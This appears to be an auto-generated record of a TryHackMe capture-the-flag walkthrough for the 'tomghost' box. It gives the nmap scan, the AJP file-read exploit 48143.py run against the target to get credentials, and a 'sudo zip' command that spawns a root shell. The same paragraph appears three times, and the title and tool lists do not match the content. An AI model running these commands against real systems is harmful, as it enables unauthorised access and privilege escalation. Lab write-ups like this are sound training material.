# Reconnaissance

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C10884DA3D212967`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/tomghost/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/tomghost/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

nmap -sC -sV We can do searchsploit ajp to find an exploit that will allow us to read sensitive configuration files. The following lets us mirror the exploit: searchsploit -m multiple/webapps/48143.py Running the exploit provides us with what looks like credentials python2 48143.py -p 8009 {target_ip} Once we log in with ssh, we get the user flag in one of the home directories: <REDACTED_FLAG>

## Concept

nmap -sC -sV We can do searchsploit ajp to find an exploit that will allow us to read sensitive configuration files. The following lets us mirror the exploit: searchsploit -m multiple/webapps/48143.py Running the exploit provides us with what looks like credentials python2 48143.py -p 8009 {target_ip} Once we log in with ssh, we get the user flag in one of the home directories: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Reconnaissance and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- sudoers

## Tools

nmap, file, john

## Phases

### analysis: nmap

nmap -sC -sV We can do searchsploit ajp to find an exploit that will allow us to read sensitive configuration files. The following lets us mirror the exploit: searchsploit -m multiple/webapps/48143.py Running the exploit provides us with what looks like credentials python2 48143.py -p 8009 {target_ip} Once we log in with ssh, we get the user flag in one of the home directories: <REDACTED_FLAG>

Documented artifact:
Getting resource at ajp13://{target_ip}:8009/asdf
----------------------------

  <display

**Expected:** 22/tcp   open  ssh        OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 f3c89f0b6ac5fe95540be9e3ba93db7c (RSA)
|   256 dd1a09f59963a3430d2d90d8e3e11fb9 (ECDSA)
|_  256 48d1301b386cc653ea3081805d0cf105 (ED25519)
53/tcp   open  tcpwrapped
8009/tcp open  ajp13      Apache Jserv (Protocol v1.3)
| ajp-methods: 
|_  Supported methods: GET HEAD POST OPTIONS
8080/tcp open  http       Apache Tomcat 9.0.30
|_http-title: Apache Tomcat/9.0.30
|_http-favicon: Apache Tomcat
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### privilege_escalation: sudoers

The merlin user can run zip as root with no password: sudo -l Using this, we can get a shell as root: sudo zip a /etc/bash.bashrc -T -TT 'bash #' From here, we can get the root flag <REDACTED_FLAG>

Documented artifact:
Matching Defaults entries for merlin on ubuntu:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User merlin may run the following commands on ubuntu:
    (root : root) NOPASSWD: /usr/bin/zip

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/tomghost/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/tomghost/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
